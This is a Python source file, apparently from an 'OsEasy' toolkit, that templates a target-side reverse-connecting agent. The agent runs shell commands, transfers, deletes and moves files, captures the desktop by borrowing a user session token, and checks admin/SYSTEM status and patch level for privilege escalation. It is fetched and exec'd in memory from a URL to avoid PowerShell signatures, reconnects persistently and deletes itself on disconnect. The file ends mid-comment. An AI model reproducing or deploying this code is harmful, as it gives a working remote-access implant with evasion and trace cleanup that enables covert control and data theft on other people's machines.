# -*- coding: utf-8 -*-
"""Python 版目标端脚本：与 PowerShell 版同一行协议，只是解释器换成 Python。

存活语义与 PS 版完全一致（1.29.0）：

  * 主动断开（收到 BYE）→ 回 BYEOK → 删掉自身文件（若这次是落盘执行）→ 退出；
  * 异常断开（EOF/网络错误）→ 不退，每 RECONNECT 秒重连一次原地址，
    连上就重新发 HELLO3，等工具箱决定恢复还是补发 BYE。

链路不变：本机 HTTP 分发脚本 → 9030 killallproc 拉起 → 目标端主动回连。
好处：不依赖 PowerShell 执行策略，脚本里没有 IEX/DownloadString 这类特征串；
代价：目标机 PATH 里要有 python（本模块支持 auto 探测 python / py -3 / python3）。

脚本通过 exec() 在内存执行，不落盘；仅用标准库，兼容 3.8。
"""
from __future__ import annotations

from oseasy_toolkit.features.agent.templates import PROTO_VERSION, RECONNECT_S

SRV_TOKEN = "__OE_SRV__"
PORT_TOKEN = "__OE_PORT__"
VER_TOKEN = "__OE_VER__"
RECONNECT_TOKEN = "__OE_RECONNECT__"
TOKEN_TOKEN = "__OE_TOKEN__"

PY_INTERPS = ("auto", "python", "py -3", "python3")

# 注意：本模板用字符串替换注入参数，不用 % 格式化——脚本自身大量使用 %
AGENT_PY = r'''# -*- coding: utf-8 -*-
# OsEasy Agent (Python) - 反向会话，仅标准库
import base64
import locale
import os
import shutil
import socket
import subprocess
import sys
import time

SRV = __OE_SRV__
PORT = __OE_PORT__
TOK = __OE_TOKEN__
VER = "__OE_VER__"
RECONNECT = __OE_RECONNECT__

_MUTEX = None


def _claim_single():
    """同机同端口只允许一个 Agent 脚本：重复投放时新脚本直接退出。

    否则两个脚本会轮流连上来：服务端接待新连接时关掉旧连接（旧脚本 10 秒后又重连
    回来），两边互相顶掉，日志里全是「断开 / 连接成功」，永远停不下来。
    """
    global _MUTEX
    if os.name != "nt":
        return True
    try:
        import ctypes
        k32 = ctypes.WinDLL("kernel32", use_last_error=True)
        k32.CreateMutexW.restype = ctypes.c_void_p
        k32.CreateMutexW.argtypes = [ctypes.c_void_p, ctypes.c_bool, ctypes.c_wchar_p]
        handle = k32.CreateMutexW(None, False, "Global\\OsEasyAgent_%d" % PORT)
        if not handle:
            return True
        if ctypes.get_last_error() == 183:       # ERROR_ALREADY_EXISTS
            return False
        _MUTEX = handle
        return True
    except Exception:
        return True


def _keepalive(sock):
    """开 TCP keepalive：母机断电/拔网线不发 FIN，不开的话 readline 永远阻塞，
    脚本既不退出也不重连（Windows 默认要 2 小时才探一次）。
    """
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
        if hasattr(socket, "ioctl") and hasattr(socket, "SIO_KEEPALIVE_VALS"):
            sock.ioctl(socket.SIO_KEEPALIVE_VALS, (1, 10000, 3000))
        elif hasattr(socket, "TCP_KEEPIDLE"):
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_KEEPIDLE, 30)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_KEEPINTVL, 5)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_KEEPCNT, 3)
    except OSError:
        pass


def _send(sock, line):
    sock.sendall((line + "\n").encode("utf-8"))


def _b64(text):
    if not isinstance(text, bytes):
        text = text.encode("utf-8", "replace")
    return base64.b64encode(text).decode("ascii")


def _unb64(text):
    return base64.b64decode(text).decode("utf-8", "replace")


def _blob(sock, tag, data):
    b = base64.b64encode(data).decode("ascii")
    _send(sock, "%sB %d" % (tag, len(b)))
    for i in range(0, len(b), 4096):
        _send(sock, b[i:i + 4096])
    _send(sock, tag + "E")


def _err(sock, text):
    _send(sock, "ERR " + _b64(str(text)))


def _self_path():
    """自己这个脚本的磁盘路径；内存执行时返回空串。

    exec(urlopen(url).read()) 是内存执行，__file__ 要么不存在、要么是 "<string>"，
    这时候没有任何文件痕迹可删 —— 这正是默认链路。
    """
    path = globals().get("__file__") or ""
    if not path or path in ("<string>", "<stdin>", "-c"):
        return ""
    try:
        if os.path.isfile(path):
            return path
    except OSError:
        pass
    return ""


def _clean_self():
    """主动断开时的痕迹清理：只删自己。删不掉也不影响退出（可能被占用/无权限）。"""
    path = _self_path()
    if not path:
        return
    try:
        os.remove(path)
    except OSError:
        try:
            os.chmod(path, 0o700)
            os.remove(path)
        except OSError:
            pass


def _ticks(path):
    try:
        return int((os.stat(path).st_mtime + 11644473600) * 10000000)
    except OSError:
        return 0


def _isdir(path):
    try:
        return os.path.isdir(path)
    except OSError:
        return False


def _drives():
    """可用磁盘根（C:\\ 等）；非 Windows 退回文件系统根，便于回环测试。"""
    if os.name != "nt":
        return [os.path.abspath(os.sep)]
    out = []
    for letter in "ABCDEFGHIJKLMNOPQRSTUVWXYZ":
        root = letter + ":\\"
        try:
            if os.path.isdir(root):
                out.append(root)
        except OSError:
            pass
    return out


def _force_remove_tree(path):
    """递归删除目录，遇到只读文件先清属性再删。

    为什么需要：Windows 上 ReadOnly 属性的文件 os.remove/rmtree 一律 PermissionError，
    而 PowerShell 的 Remove-Item -Force 会自动清只读。两种模式行为不一致，用户会以为是
    「Python 模式的删除坏了」。这里对齐 -Force 的语义。
    """
    def onerror(func, target, exc_info):
        try:
            os.chmod(target, 0o700)      # 清只读（Windows 只看写位）
            func(target)
        except Exception:
            raise exc_info[1]            # 清不掉就把原始错误抛出去，别假装成功

    # onerror 在 3.12 起被 onexc 取代，但现场是 3.8，用 onerror（两版都认）
    shutil.rmtree(path, onerror=onerror)


def _elev_info(user):
    """身份 / 管理员 / SYSTEM / 构建号+UBR：提权判定与日志都要这四项。

    UBR 必须从注册表取 —— platform.version() 一般只有 10.0.19045，没有修订号，
    缺它就无法和 CVE 的修复基线比较（19045.7724 受影响、19045.7725 已修复）。

    user 必须由调用方传进来（1.29.0 修正）：以前这里直接读全局 user，而 user 只在
    main() 里定义，结果是 ELEV 必抛 NameError —— Python 模式的「提权自检」从来没成过。
    """
    admin = "0"
    build = ubr = 0
    if os.name == "nt":
        try:
            import ctypes
            if ctypes.windll.shell32.IsUserAnAdmin():
                admin = "1"
        except Exception:
            pass
        try:
            import winreg
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                                r"SOFTWARE\Microsoft\Windows NT\CurrentVersion") as key:
                build = int(winreg.QueryValueEx(key, "CurrentBuildNumber")[0])
                ubr = int(winreg.QueryValueEx(key, "UBR")[0])
        except Exception:
            build = ubr = 0
        if not build:
            try:
                build = sys.getwindowsversion().build
            except Exception:
                build = 0
    low = (user or "").strip().lower()
    is_system = "1" if (low == "system" or low.endswith("\\system")) else "0"
    return [user or "?", admin, is_system, "%d.%d" % (build, ubr)]


_SHOT_WORKER_SRC = r"""
import ctypes
import struct
import zlib
from ctypes import wintypes


def _capture_desktop_png():
    user32 = ctypes.WinDLL("user32", use_last_error=True)
    gdi32 = ctypes.WinDLL("gdi32", use_last_error=True)
    user32.SetProcessDPIAware()
    user32.GetSystemMetrics.restype = ctypes.c_int
    user32.GetSystemMetrics.argtypes = [ctypes.c_int]
    # 多显示器用虚拟桌面尺寸：SM_XVIRTUALSCREEN/SM_YVIRTUALSCREEN/
    # SM_CXVIRTUALSCREEN/SM_CYVIRTUALSCREEN = 76..79
    vx = user32.GetSystemMetrics(76)
    vy = user32.GetSystemMetrics(77)
    w = user32.GetSystemMetrics(78)
    h = user32.GetSystemMetrics(79)
    if w <= 0 or h <= 0:
        raise RuntimeError("取不到虚拟桌面尺寸（当前会话没有可见桌面）")
    user32.GetDC.restype = wintypes.HDC
    user32.GetDC.argtypes = [wintypes.HWND]
    user32.ReleaseDC.restype = ctypes.c_int
    user32.ReleaseDC.argtypes = [wintypes.HWND, wintypes.HDC]
    gdi32.CreateCompatibleDC.restype = wintypes.HDC
    gdi32.CreateCompatibleDC.argtypes = [wintypes.HDC]
    gdi32.CreateCompatibleBitmap.restype = wintypes.HBITMAP
    gdi32.CreateCompatibleBitmap.argtypes = [wintypes.HDC, ctypes.c_int, ctypes.c_int]
    gdi32.SelectObject.restype = wintypes.HGDIOBJ
    gdi32.SelectObject.argtypes = [wintypes.HDC, wintypes.HGDIOBJ]
    gdi32.BitBlt.restype = wintypes.BOOL
    gdi32.BitBlt.argtypes = [wintypes.HDC, ctypes.c_int, ctypes.c_int,
                             ctypes.c_int, ctypes.c_int, wintypes.HDC,
                             ctypes.c_int, ctypes.c_int, wintypes.DWORD]
    gdi32.GetDIBits.restype = ctypes.c_int
    gdi32.GetDIBits.argtypes = [wintypes.HDC, wintypes.HBITMAP, wintypes.UINT,
                                wintypes.UINT, ctypes.c_void_p,
                                ctypes.c_void_p, wintypes.UINT]
    gdi32.DeleteObject.restype = wintypes.BOOL
    gdi32.DeleteObject.argtypes = [wintypes.HGDIOBJ]
    gdi32.DeleteDC.restype = wintypes.BOOL
    gdi32.DeleteDC.argtypes = [wintypes.HDC]
    hdesk = user32.GetDC(None)
    if not hdesk:
        raise RuntimeError("GetDC 失败：拿不到屏幕设备上下文")
    memdc = gdi32.CreateCompatibleDC(hdesk)
    bmp = gdi32.CreateCompatibleBitmap(hdesk, w, h) if memdc else None
    if not memdc or not bmp:
        if memdc:
            gdi32.DeleteDC(memdc)
        user32.ReleaseDC(None, hdesk)
        raise RuntimeError("建不了离屏位图（%dx%d）" % (w, h))

    class BMIH(ctypes.Structure):
        _fields_ = [("biSize", ctypes.c_uint32), ("biWidth", ctypes.c_int32),
                    ("biHeight", ctypes.c_int32), ("biPlanes", ctypes.c_uint16),
                    ("biBitCount", ctypes.c_uint16),
                    ("biCompression", ctypes.c_uint32),
                    ("biSizeImage", ctypes.c_uint32),
                    ("biXPelsPerMeter", ctypes.c_int32),
                    ("biYPelsPerMeter", ctypes.c_int32),
                    ("biClrUsed", ctypes.c_uint32),
                    ("biClrImportant", ctypes.c_uint32)]

    old = gdi32.SelectObject(memdc, bmp)
    try:
        if not gdi32.BitBlt(memdc, 0, 0, w, h, hdesk, vx, vy, 0x00CC0020):
            raise RuntimeError("BitBlt 失败（错误码 %d）——桌面可能被锁或不可见"
                               % ctypes.get_last_error())
        bi = BMIH()
        bi.biSize = ctypes.sizeof(BMIH)
        bi.biWidth = w
        bi.biHeight = -h
        bi.biPlanes = 1
        bi.biBitCount = 32
        bi.biCompression = 0
        buf = ctypes.create_string_buffer(w * h * 4)
        if not gdi32.GetDIBits(memdc, bmp, 0, h, buf, ctypes.byref(bi), 0):
            raise RuntimeError("GetDIBits 失败（错误码 %d）" % ctypes.get_last_error())
    finally:
        gdi32.SelectObject(memdc, old)
        gdi32.DeleteObject(bmp)
        gdi32.DeleteDC(memdc)
        user32.ReleaseDC(None, hdesk)

    raw = bytearray(buf.raw[:w * h * 4])
    raw[0::4], raw[2::4] = raw[2::4], raw[0::4]
    raw[3::4] = b"\xff" * (w * h)
    stride = w * 4
    payload = b"".join(b"\x00" + bytes(raw[y * stride:(y + 1) * stride])
                        for y in range(h))

    def chunk(tag, data):
        return (struct.pack(">I", len(data)) + tag + data
                + struct.pack(">I", zlib.crc32(tag + data) & 0xFFFFFFFF))

    ihdr = struct.pack(">IIBBBBB", w, h, 8, 6, 0, 0, 0)
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr)
            + chunk(b"IDAT", zlib.compress(payload, 6)) + chunk(b"IEND", b""))
"""
_shot_ns = {}
exec(_SHOT_WORKER_SRC, _shot_ns)


def _session_id():
    # 当前进程所在会话号；非 Windows 返回 -1
    if os.name != "nt":
        return -1
    import ctypes
    from ctypes import wintypes
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.GetCurrentProcessId.restype = wintypes.DWORD
    k32.ProcessIdToSessionId.restype = wintypes.BOOL
    k32.ProcessIdToSessionId.argtypes = [wintypes.DWORD,
                                         ctypes.POINTER(wintypes.DWORD)]
    sid = wintypes.DWORD(0)
    if not k32.ProcessIdToSessionId(k32.GetCurrentProcessId(), ctypes.byref(sid)):
        return -1
    return int(sid.value)


def _shot_via_user_session():
    # 会话 0 的 SYSTEM Agent 截不到交互桌面：取活动用户的令牌，在用户会话里起一个
    # 同脚本的 Python worker（winsta0\default + CreateProcessAsUser），由它抓屏写 PNG。
    import base64
    import ctypes
    import tempfile
    import uuid
    from ctypes import wintypes

    adv = ctypes.WinDLL("advapi32", use_last_error=True)
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    wts = ctypes.WinDLL("wtsapi32", use_last_error=True)

    class LUID(ctypes.Structure):
        _fields_ = [("LowPart", wintypes.DWORD), ("HighPart", ctypes.c_long)]

    class LUID_AND_ATTRIBUTES(ctypes.Structure):
        _fields_ = [("Luid", LUID), ("Attributes", wintypes.DWORD)]

    class TOKEN_PRIVILEGES(ctypes.Structure):
        _fields_ = [("PrivilegeCount", wintypes.DWORD),
                    ("Privileges", LUID_AND_ATTRIBUTES * 1)]

    class WTS_SESSION_INFO(ctypes.Structure):
        _fields_ = [("SessionId", wintypes.DWORD),
                    ("pWinStationName", wintypes.LPWSTR),
                    ("State", ctypes.c_int)]

    class STARTUPINFO(ctypes.Structure):
        _fields_ = [
            ("cb", wintypes.DWORD), ("lpReserved", wintypes.LPWSTR),
            ("lpDesktop", wintypes.LPWSTR), ("lpTitle", wintypes.LPWSTR),
            ("dwX", wintypes.DWORD), ("dwY", wintypes.DWORD),
            ("dwXSize", wintypes.DWORD), ("dwYSize", wintypes.DWORD),
            ("dwXCountChars", wintypes.DWORD),
            ("dwYCountChars", wintypes.DWORD),
            ("dwFillAttribute", wintypes.DWORD), ("dwFlags", wintypes.DWORD),
            ("wShowWindow", wintypes.WORD), ("cbReserved2", wintypes.WORD),
            ("lpReserved2", ctypes.c_void_p),
            ("hStdInput", wintypes.HANDLE), ("hStdOutput", wintypes.HANDLE),
            ("hStdError", wintypes.HANDLE)]

    class PROCESS_INFORMATION(ctypes.Structure):
        _fields_ = [("hProcess", wintypes.HANDLE),
                    ("hThread", wintypes.HANDLE),
                    ("dwProcessId", wintypes.DWORD),
                    ("dwThreadId", wintypes.DWORD)]

    k32.GetCurrentProcess.restype = wintypes.HANDLE
    k32.CloseHandle.restype = wintypes.BOOL
    k32.CloseHandle.argtypes = [wintypes.HANDLE]
    adv.OpenProcessToken.restype = wintypes.BOOL
    adv.OpenProcessToken.argtypes = [wintypes.HANDLE, wintypes.DWORD,
                                     ctypes.POINTER(wintypes.HANDLE)]
    adv.LookupPrivilegeValueW.restype = wintypes.BOOL
    adv.LookupPrivilegeValueW.argtypes = [wintypes.LPCWSTR, wintypes.LPCWSTR,
                                          ctypes.POINTER(LUID)]
    adv.AdjustTokenPrivileges.restype = wintypes.BOOL
    adv.AdjustTokenPrivileges.argtypes = [wintypes.HANDLE, wintypes.BOOL,
                                          ctypes.POINTER(TOKEN_PRIVILEGES),
                                          wintypes.DWORD, ctypes.c_void_p,
                                          ctypes.c_void_p]
    h_self = wintypes.HANDLE()
    if not adv.OpenProcessToken(k32.GetCurrentProcess(), 0x28,
                                ctypes.byref(h_self)):
        raise RuntimeError("OpenProcessToken 失败（%d）" % ctypes.get_last_error())
    try:
        for priv in ("SeTcbPrivilege", "SeAssignPrimaryTokenPrivilege",
                     "SeIncreaseQuotaPrivilege"):
            luid = LUID()
            if not adv.LookupPrivilegeValueW(None, priv, ctypes.byref(luid)):
                continue
            tp = TOKEN_PRIVILEGES()
            tp.PrivilegeCount = 1
            tp.Privileges[0].Luid = luid
            tp.Privileges[0].Attributes = 2
            adv.AdjustTokenPrivileges(h_self, False, ctypes.byref(tp),
                                      ctypes.sizeof(tp), None, None)
    finally:
        k32.CloseHandle(h_self)

    k32.WTSGetActiveConsoleSessionId.restype = wintypes.DWORD
    console = int(k32.WTSGetActiveConsoleSessionId())
    candidates = []
    if console > 0:
        candidates.append(console)
    wts.WTSEnumerateSessionsW.restype = wintypes.BOOL
    wts.WTSEnumerateSessionsW.argtypes = [
        wintypes.HANDLE, wintypes.DWORD, wintypes.DWORD,
        ctypes.POINTER(ctypes.POINTER(WTS_SESSION_INFO)),
        ctypes.POINTER(wintypes.DWORD)]
    wts.WTSFreeMemory.argtypes = [ctypes.c_void_p]
    info_p = ctypes.POINTER(WTS_SESSION_INFO)()
    count = wintypes.DWORD(0)
    if wts.WTSEnumerateSessionsW(None, 0, 1, ctypes.byref(info_p),
                                 ctypes.byref(count)):
        try:
            extra = []
            for i in range(count.value):
                item = info_p[i]
                if item.State == 0 and item.SessionId > 0 \
                        and item.SessionId not in candidates:
                    extra.append(int(item.SessionId))
            extra.sort()
            candidates.extend(extra)
        finally:
            wts.WTSFreeMemory(info_p)

    wts.WTSQueryUserToken.restype = wintypes.BOOL
    wts.WTSQueryUserToken.argtypes = [wintypes.DWORD,
                                      ctypes.POINTER(wintypes.HANDLE)]
    adv.DuplicateTokenEx.restype = wintypes.BOOL
    adv.DuplicateTokenEx.argtypes = [wintypes.HANDLE, wintypes.DWORD,
                                     ctypes.c_void_p, ctypes.c_int,
                                     ctypes.c_int,
                                     ctypes.POINTER(wintypes.HANDLE)]
    primary = None
    last_err = 0
    for session in candidates:
        tok = wintypes.HANDLE()
        if not wts.WTSQueryUserToken(session, ctypes.byref(tok)):
            last_err = ctypes.get_last_error()
            continue
        dup = wintypes.HANDLE()
        if not adv.DuplicateTokenEx(tok, 0x02000000, None, 2, 1,
                                    ctypes.byref(dup)):
            last_err = ctypes.get_last_error()
            k32.CloseHandle(tok)
            continue
        k32.CloseHandle(tok)
        primary = dup
        break
    if primary is None:
        raise RuntimeError("WTSQueryUserToken 失败：没有可用的用户会话（%d）"
                           % last_err)

    root = os.environ.get("SystemRoot") or "C:\\Windows"
    folder = os.path.join(root, "Temp")
    if not os.path.isdir(folder):
        folder = tempfile.gettempdir()
    out_path = os.path.join(folder, "oe_shot_%d_%s.png"
                            % (os.getpid(), uuid.uuid4().hex[:10]))
    worker_src = _SHOT_WORKER_SRC + """
import sys
try:
    open(sys.argv[1], "wb").write(_capture_desktop_png())
except Exception:
    import traceback
    open(sys.argv[1] + ".err", "w").write(traceback.format_exc())
    raise
"""
    boot = ("import base64;exec(base64.b64decode(%r))"
            % base64.b64encode(worker_src.encode("utf-8")).decode("ascii"))
    exe = sys.executable or ""
    if not exe:
        k32.CloseHandle(primary)
        raise RuntimeError("拿不到当前 Python 解释器路径")
    cmdline = subprocess.list2cmdline([exe, "-c", boot, out_path])

    adv.CreateProcessAsUserW.restype = wintypes.BOOL
    adv.CreateProcessAsUserW.argtypes = [
        wintypes.HANDLE, wintypes.LPCWSTR, wintypes.LPWSTR, ctypes.c_void_p,
        ctypes.c_void_p, wintypes.BOOL, wintypes.DWORD, ctypes.c_void_p,
        wintypes.LPCWSTR, ctypes.POINTER(STARTUPINFO),
        ctypes.POINTER(PROCESS_INFORMATION)]
    si = STARTUPINFO()
    si.cb = ctypes.sizeof(STARTUPINFO)
    si.lpDesktop = "winsta0\\default"
    si.dwFlags = 0x00000001
    si.wShowWindow = 0
    pi = PROCESS_INFORMATION()
    cmd_buf = ctypes.create_unicode_buffer(cmdline)
    ok = adv.CreateProcessAsUserW(primary, None, cmd_buf, None, None, False,
                                  0x08000000, None, None, ctypes.byref(si),
                                  ctypes.byref(pi))
    err = ctypes.get_last_error()
    k32.CloseHandle(primary)
    if not ok:
        raise RuntimeError("CreateProcessAsUser 失败（%d）" % err)

    k32.WaitForSingleObject.restype = wintypes.DWORD
    k32.WaitForSingleObject.argtypes = [wintypes.HANDLE, wintypes.DWORD]
    k32.GetExitCodeProcess.restype = wintypes.BOOL
    k32.GetExitCodeProcess.argtypes = [wintypes.HANDLE,
                                       ctypes.POINTER(wintypes.DWORD)]
    k32.TerminateProcess.restype = wintypes.BOOL
    k32.TerminateProcess.argtypes = [wintypes.HANDLE, wintypes.UINT]
    try:
        wait = k32.WaitForSingleObject(pi.hProcess, 20000)
        timed_out = wait != 0
        if timed_out:
            k32.TerminateProcess(pi.hProcess, 1)
        code = wintypes.DWORD(0)
        k32.GetExitCodeProcess(pi.hProcess, ctypes.byref(code))
    finally:
        k32.CloseHandle(pi.hThread)
        k32.CloseHandle(pi.hProcess)

    err_file = out_path + ".err"
    try:
        if timed_out:
            raise RuntimeError("用户会话截图进程超时（20 秒）")
        if os.path.isfile(out_path) and os.path.getsize(out_path) > 8:
            with open(out_path, "rb") as fh:
                data = fh.read()
            if data[:8] == b"\x89PNG\r\n\x1a\n":
                return data
        msg = ""
        if os.path.isfile(err_file):
            try:
                with open(err_file, "r", encoding="utf-8", errors="replace") as fh:
                    msg = fh.read().strip()
            except OSError:
                pass
        detail = ("：" + msg[-300:]) if msg else ""
        raise RuntimeError("用户会话截图失败（退出码 %d）%s"
                           % (int(code.value), detail))
    finally:
        for path in (out_path, err_file):
            try:
                os.remove(path)
            except OSError:
                pass


def _shot_png():
    # 交互会话（非 0）：本地 GDI 直抓；会话 0：借用户会话里的 worker 抓
    if os.name != "nt":
        raise RuntimeError("shot unsupported on this platform")
    if _session_id() == 0:
        return _shot_via_user_session()
    return _shot_ns["_capture_desktop_png"]()


def _exec(cmd):
    """执行命令并把输出统一成 UTF-8。

    中文 Windows 上 cmd.exe 的输出是 GBK，客户端按 UTF-8 解会乱码，所以先用
    系统首选编码解、再按 UTF-8 编回去。超时兜底：proc.kill() 之后子进程的孙子
    可能仍持有管道，communicate() 不带超时会永久阻塞，因此必须带超时；
    第二次超时就关掉读端，返回已能拿到的部分。

    120 秒是目标端自己的上限（PS 版没有，见 templates.py 的说明）：客户端已经
    改成「代理正忙时跳过心跳」，所以两边都不会把长命令误判成掉线。
    """
    try:
        proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE,
                                stderr=subprocess.STDOUT)
        try:
            out = proc.communicate(timeout=120)[0]
        except subprocess.TimeoutExpired:
            proc.kill()
            try:
                out = proc.communicate(timeout=5)[0] + b"\r\n[timeout]"
            except subprocess.TimeoutExpired:
                # 孙子进程还握着管道，communicate 不会再返回：关掉读端
                try:
                    if proc.stdout is not None:
                        proc.stdout.close()
                except Exception:
                    pass
                out = b"[timeout] (output not captured)"
    except Exception as exc:
        out = ("exec failed: " + str(exc)).encode("utf-8", "replace")
    try:
        text = (out or b"").decode(locale.getpreferredencoding(False), "replace")
    except Exception:
        text = (out or b"").decode("utf-8", "replace")
    return text.encode("utf-8", "replace")


def _serve(sock, reader, user, sid, host):
    """跑一遍命令循环；收到 BYE 返回 True（调用方据此清理并退出）。"""
    while True:
        raw = reader.readline()
        if not raw:
            return False                    # 连接断了：异常断开，交给外层重连
        line = raw.decode("utf-8", "replace").rstrip("\r\n")
        if not line.strip():
            continue
        parts = line.split(" ")
        cmd = parts[0]
        try:
            if cmd == "PING":
                _send(sock, "PONG " + time.strftime("%Y-%m-%dT%H:%M:%S"))
            elif cmd == "VER":
                _send(sock, "VER " + _b64(VER))
            elif cmd == "ELEV":
                _send(sock, "ELEV " + _b64("|".join(_elev_info(user))))
            elif cmd == "INFO":
                info = [user, sid, host, "%s %s" % (sys.platform, sys.version.split()[0])]
                _send(sock, "INFO " + _b64("|".join(info)))
            elif cmd == "PWD":
                _send(sock, "PWD " + _b64(os.getcwd()))
            elif cmd == "DRIVES":
                _send(sock, "DRIVES " + _b64("|".join(_drives())))
            elif cmd == "STAT":
                path = _unb64(parts[1])
                if not os.path.exists(path):
                    _err(sock, "not found: " + path)
                else:
                    size = 0 if _isdir(path) else os.path.getsize(path)
                    typ = "D" if _isdir(path) else "F"
                    _send(sock, "STAT %s|%d|%d|%s"
                          % (_b64(os.path.abspath(path)), size, _ticks(path), typ))
            elif cmd == "LS":
                # 先收集全部行、最后一次性发 LSB/E.../LSE：边做边发的话，
                # 中途失败插进来的 ERR 会让客户端按 count 读取时永久错位
                path = _unb64(parts[1])
                if not _isdir(path):
                    _err(sock, "not a directory: " + path)
                else:
                    rows = []
                    for name in os.listdir(path):
                        full = os.path.join(path, name)
                        typ = "D" if _isdir(full) else "F"
                        try:
                            size = 0 if typ == "D" else os.path.getsize(full)
                        except OSError:
                            continue      # 单条取大小失败就跳过，count 相应减少
                        rows.append("E %s|%d|%d|%s"
                                    % (_b64(name), size, _ticks(full), typ))
                    _send(sock, "LSB %d" % len(rows))
                    for row in rows:
                        _send(sock, row)
                    _send(sock, "LSE")
            elif cmd == "GETB":
                path = _unb64(parts[1])
                off = int(parts[2])
                length = int(parts[3])
                with open(path, "rb") as fh:
                    fh.seek(off)
                    _blob(sock, "DB", fh.read(length))
            elif cmd == "PUTB":
                # 建目录/开文件必须在 READY 之前：失败时客户端还没开始发分片，
                # 这时回 ERR 不会插进分片流中间（PS 版也是这个顺序）
                path = _unb64(parts[1])
                try:
                    parent = os.path.dirname(path)
                    if parent and not os.path.isdir(parent):
                        os.makedirs(parent, exist_ok=True)
                    fh = open(path, "wb")
                except Exception as exc:
                    _err(sock, "%s: %s" % (type(exc).__name__, exc))
                    continue
                _send(sock, "READY")
                got = 0
                bad = ""
                try:
                    while True:
                        raw2 = reader.readline()
                        if not raw2:
                            bad = "connection lost mid-upload"
                            break
                        body = raw2.decode("ascii", "replace").rstrip("\r\n")
                        if body == "DONE":
                            break
                        try:
                            data = base64.b64decode(body)
                        except Exception as exc:
                            bad = "bad chunk: %s" % exc
                            break
                        fh.write(data)
                        got += len(data)
                finally:
                    fh.close()
                if bad:
                    # 半截文件不能留在目标机（1.29.0）：删掉再报错
                    try:
                        os.remove(path)
                    except OSError:
                        pass
                    _err(sock, "上传分片损坏，已删除半成品: %s（%s）" % (path, bad))
                    continue
                _send(sock, "PUTOK %d" % got)
            elif cmd == "SHOT":
                try:
                    _blob(sock, "SHOT", _shot_png())
                except Exception as exc:
                    _err(sock, "shot failed: " + str(exc))
            elif cmd == "EXEC":
                _blob(sock, "XB", _exec(_unb64(parts[1])))
            # ---- 文件操作：与 PowerShell 版同一套语义与同一套文案 ----
            elif cmd == "MKDIR":
                path = _unb64(parts[1])
                try:
                    os.makedirs(path, exist_ok=True)
                except Exception as exc:
                    _err(sock, "新建目录失败: %s" % exc)
                    continue
                if not os.path.isdir(path):
                    _err(sock, "新建目录失败: 创建后目录不存在: %s" % path)
                else:
                    _send(sock, "OK")
            elif cmd == "RM":
                path = _unb64(parts[1])
                try:
                    if _isdir(path):
                        _force_remove_tree(path)
                    elif os.path.exists(path):
                        os.remove(path)
                    else:
                        raise OSError("路径不存在: %s" % path)
                except Exception as exc:
                    _err(sock, "删除失败: %s" % exc)
                    continue
                if os.path.exists(path):
                    _err(sock, "删除未完成，路径仍存在（被占用或无权限）: %s" % path)
                else:
                    _send(sock, "OK")
            elif cmd == "REN":
                src, dst = _unb64(parts[1]), _unb64(parts[2])
                try:
                    shutil.move(src, dst)     # 可跨卷（os.replace 跨盘会直接失败）
                except Exception as exc:
                    _err(sock, "改名/移动失败: %s" % exc)
                    continue
                if not os.path.exists(dst):
                    _err(sock, "移动后目标不存在: %s" % dst)
                else:
                    _send(sock, "OK")
            elif cmd == "CP":
                src, dst = _unb64(parts[1]), _unb64(parts[2])
                try:
                    if _isdir(src):
                        shutil.copytree(src, dst, dirs_exist_ok=True)
                    else:
                        shutil.copy2(src, dst)
                except Exception as exc:
                    _err(sock, "复制失败: %s" % exc)
                    continue
                if not os.path.exists(dst):
                    _err(sock, "复制后目标不存在: %s" % dst)
                else:
                    _send(sock, "OK")
            elif cmd == "BYE":
                _send(sock, "BYEOK")
                return True
            else:
                _err(sock, "unknown command: " + cmd)
        except Exception as exc:
            try:
                _err(sock, "%s: %s" % (type(exc).__name__, exc))
            except Exception:
                return False


def main():
    if not _claim_single():
        return
    user = os.environ.get("USERNAME") or os.environ.get("USER") or "?"
    host = os.environ.get("COMPUTERNAME") or socket.gethostname()
    sid = "1"
    if os.name == "nt":
        try:
            import ctypes
            pid = ctypes.c_ulong()
            ctypes.windll.kernel32.ProcessIdToSessionId(
                ctypes.windll.kernel32.GetCurrentProcessId(), ctypes.byref(pid))
            sid = str(pid.value)
        except Exception:
            pass
    while True:
        try:
            sock = socket.create_connection((SRV, PORT), timeout=20)
        except OSError:
            # 连不上（工具箱可能已退出/还没起来）：保活，等它回来
            time.sleep(RECONNECT)
            continue
        sock.settimeout(None)
        _keepalive(sock)
        reader = sock.makefile("rb")
        # HELLO 必须走 base64：中文用户名/机器名用 ASCII 编码会抛 UnicodeEncodeError，
        # 被兜底吞掉后表现为「投放成功但等不到反连」
        if TOK:
            _send(sock, "HELLO4 " + _b64("%s|%s|%s|%s|%s"
                                        % (VER, user, sid, host, TOK)))
        else:
            _send(sock, "HELLO3 " + _b64("%s|%s|%s|%s" % (VER, user, sid, host)))
        bye = False
        try:
            bye = _serve(sock, reader, user, sid, host)
        except Exception:
            bye = False
        finally:
            try:
                sock.close()
            except Exception:
                pass
        if bye:
            # 主动断开：先清理痕迹（内存执行时无文件可删）再退出
            _clean_self()
            return
        # 异常断开：保活重连，等工具箱回来决定恢复还是放弃
        time.sleep(RECONNECT)


try:
    main()
except Exception:
    # 静默退出是历史行为（HELLO 的中文用户名曾在这里被整段吞掉，表现为
    # "投放成功但永远等不到反连"）；排查时设环境变量 OE_DEBUG=1 打印栈
    if os.environ.get("OE_DEBUG"):
        import traceback
        traceback.print_exc()
'''


def build_py_script(srv, port, reconnect=RECONNECT_S, version=PROTO_VERSION,
                    token=""):
    """把回连地址/端口/版本/重连间隔注入 Python 版脚本，返回字节。"""
    text = (AGENT_PY.replace(SRV_TOKEN, repr(str(srv)))
            .replace(PORT_TOKEN, str(int(port)))
            .replace(VER_TOKEN, str(version))
            .replace(RECONNECT_TOKEN, str(int(reconnect)))
            .replace(TOKEN_TOKEN, repr(str(token or ""))))
    return text.encode("utf-8")


def _py_code(url):
    return ("import urllib.request;exec(urllib.request.urlopen(%r).read())" % url)


# auto 模式的尝试顺序。py -3 排第一：Windows 的 py 启动器（PEP 397）只会拉起
